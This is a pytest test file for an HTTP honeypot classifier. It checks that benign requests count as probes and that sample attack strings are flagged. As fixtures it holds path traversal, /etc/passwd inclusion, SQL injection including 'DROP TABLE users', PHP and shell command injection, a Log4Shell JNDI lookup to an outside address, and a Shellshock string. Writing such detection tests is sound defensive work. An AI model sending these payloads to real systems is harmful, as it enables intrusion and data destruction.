"""Unit tests: HTTP honeypot request classification (FR-01, T-03; honeypot_classify.py)."""

from __future__ import annotations

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "sensors" / "http-honeypot"))

from honeypot_classify import (
    EXPLOIT_RULES,
    HTTP_EXPLOIT_ATTEMPT,
    HTTP_PROBE,
    LOGIN_FAILED,
    classify,
    matched_rules,
)

BENIGN_PARTS = [
    ["/products", "cat=shoes&sort=asc", "Mozilla/5.0 (X11; Linux x86_64)"],
    ["/index.php", "a=1&id=5&page=2", "curl/8.5.0"],
    ["/admin", "", "python-requests/2.32.0"],
    ["/.env", "", ""],
    ["/search", "q=how+to+reset+my+password", "Mozilla/5.0"],
    ["/shop", "item=sh", "Mozilla/5.0"],
]


@pytest.mark.parametrize("parts", BENIGN_PARTS)
def test_ordinary_requests_are_probes(parts: list[str]) -> None:
    assert classify(parts=parts, has_credentials=False) == (HTTP_PROBE, [])


@pytest.mark.parametrize(
    ("payload", "rule"),
    [
        ("file=../../etc/hosts", "path_traversal"),
        ("file=..%2f..%2fetc%2fhosts", "path_traversal"),
        ("file=..%252f..%252fetc%252fhosts", "path_traversal"),  # double encoded
        ("page=/etc/passwd", "local_file_inclusion"),
        ("id=1 UNION SELECT user,pass FROM t", "sql_injection"),
        ("id=1' OR '1'='1", "sql_injection"),
        ("id=1;SELECT sleep(5)", "sql_injection"),
        ("id=1;DROP TABLE users", "sql_injection"),
        ("q=select * from information_schema.tables", "sql_injection"),
        ("q=<script>alert(1)</script>", "xss"),
        ("q=<?php system($_GET[1]); ?>", "php_code_injection"),
        ("cmd=;cat /etc/hostname", "command_injection"),
        ("cmd=$(whoami)", "command_injection"),
        ("x=${jndi:ldap://198.51.100.9/a}", "log4shell"),
        ("x=() { :; }; /bin/true", "shellshock"),
    ],
)
def test_each_exploit_rule_fires(payload: str, rule: str) -> None:
    assert rule in matched_rules(["/index.php", payload])
    event_type, rules = classify(parts=["/index.php", payload], has_credentials=False)
    assert event_type == HTTP_EXPLOIT_ATTEMPT
    assert rule in rules


def test_every_rule_is_exercised_by_a_test_case() -> None:
    covered = {
        "path_traversal",
        "local_file_inclusion",
        "sql_injection",
        "xss",
        "php_code_injection",
        "command_injection",
        "log4shell",
        "shellshock",
    }
    assert covered == set(EXPLOIT_RULES)


def test_credential_post_is_login_failed() -> None:
    parts = ["/wp-login.php", "", "python-requests/2.32.0", "admin", "hunter2"]
    assert classify(parts=parts, has_credentials=True) == (LOGIN_FAILED, [])


def test_exploit_pattern_wins_over_credentials() -> None:
    parts = ["/admin", "", "ua", "admin' OR '1'='1", "x"]
    event_type, rules = classify(parts=parts, has_credentials=True)
    assert event_type == HTTP_EXPLOIT_ATTEMPT
    assert rules == ["sql_injection"]


def test_user_agent_is_scanned_too() -> None:
    parts = ["/", "", "${jndi:ldap://198.51.100.9/a}"]
    assert classify(parts=parts, has_credentials=False) == (HTTP_EXPLOIT_ATTEMPT, ["log4shell"])
